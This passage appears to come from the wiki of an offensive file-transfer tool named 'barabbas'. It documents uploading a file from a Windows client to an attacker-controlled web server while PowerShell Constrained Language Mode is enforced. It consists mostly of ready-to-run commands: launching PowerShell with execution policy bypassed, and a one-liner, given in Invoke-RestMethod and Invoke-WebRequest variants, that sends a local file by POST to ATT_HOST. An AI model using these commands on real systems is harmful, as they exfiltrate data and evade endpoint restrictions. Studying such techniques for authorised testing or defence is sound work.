  * possible, when only [allowed types](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_language_modes#constrainedlanguage-mode) are used

### [LOW PRIV] HTTP + no password authentication

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**1. [SERVER] setup web server**

```
sudo su
barabbas -da -de -p 80 -i 192.168.5.11 -a 192.168.5.16
```

**2. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**3. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="80";
$ATT_PATH="/";
$LFILE="testfile_200MB";
```

**NOTE**: copy target file to current directory

**4. [CLIENT] confirm Constrained Language Mode is enforced**

```
$ExecutionContext.SessionState.LanguageMode;
```

**5. [CLIENT] upload file**

```
echo '[*] STARTING FILE UPLOAD'; $curr_dir=$pwd; $ATT_URL="http://$ATT_HOST`:$ATT_PORT$ATT_PATH"; "--4a39c46b-6e4f-4633-85de-2c384ff84f27`nContent-Disposition: form-data; name=`"file`"; filename=`"$LFILE`"`nContent-Type: application/octet-stream" | Out-File -FilePath $curr_dir\body_file_prefix; "--4a39c46b-6e4f-4633-85de-2c384ff84f27--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -Raw $curr_dir\body_file_prefix, $curr_dir\$LFILE, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-RestMethod -UseBasicParsing -Uri $ATT_URL -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=4a39c46b-6e4f-4633-85de-2c384ff84f27"); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; $matches['result']; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body; $out=certutil.exe -hashfile $LFILE MD5; $md5=$out.split('`n')[1]; echo "[*] LOCAL MD5 (CLIENT): $md5  $LFILE";
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/spec/barabbas_-_client_-_win_-_ul_-_spec_-_Invoke-RestMethod_-_CLM_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/spec/barabbas_-_client_-_win_-_ul_-_spec_-_Invoke-RestMethod_-_CLM_-_2-2.jpg">
  </kbd>
</p>

## `Invoke-WebRequest` - file upload with CLM

* **NOTE**: works with CLM (Constrained Language Mode), in specific client configurations
  * simplified form of previously documented file transfer techniques (HTTP/cleartext only)
  * possible, when only [allowed types](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_language_modes#constrainedlanguage-mode) are used

### [LOW PRIV] HTTP + no password authentication

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**1. [SERVER] setup web server**

```
sudo su
barabbas -da -de -p 80 -i 192.168.5.11 -a 192.168.5.16
```

**2. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**3. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="80";
$ATT_PATH="/";
$LFILE="testfile_200MB";
```

**NOTE**: copy target file to current directory

**4. [CLIENT] confirm Constrained Language Mode is enforced**

```
$ExecutionContext.SessionState.LanguageMode;
```

**5. [CLIENT] upload file**

```
echo '[*] STARTING FILE UPLOAD'; $curr_dir=$pwd; $ATT_URL="http://$ATT_HOST`:$ATT_PORT$ATT_PATH"; "--4a39c46b-6e4f-4633-85de-2c384ff84f27`nContent-Disposition: form-data; name=`"file`"; filename=`"$LFILE`"`nContent-Type: application/octet-stream" | Out-File -FilePath $curr_dir\body_file_prefix; "--4a39c46b-6e4f-4633-85de-2c384ff84f27--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -Raw $curr_dir\body_file_prefix, $curr_dir\$LFILE, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-WebRequest -UseBasicParsing -Uri $ATT_URL -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=4a39c46b-6e4f-4633-85de-2c384ff84f27"); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; $matches['result']; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body; $out=certutil.exe -hashfile $LFILE MD5; $md5=$out.split('`n')[1]; echo "[*] LOCAL MD5 (CLIENT): $md5  $LFILE";
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/spec/barabbas_-_client_-_win_-_ul_-_spec_-_Invoke-WebRequest_-_CLM_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/spec/barabbas_-_client_-_win_-_ul_-_spec_-_Invoke-WebRequest_-_CLM_-_2-2.jpg">
  </kbd>
</p>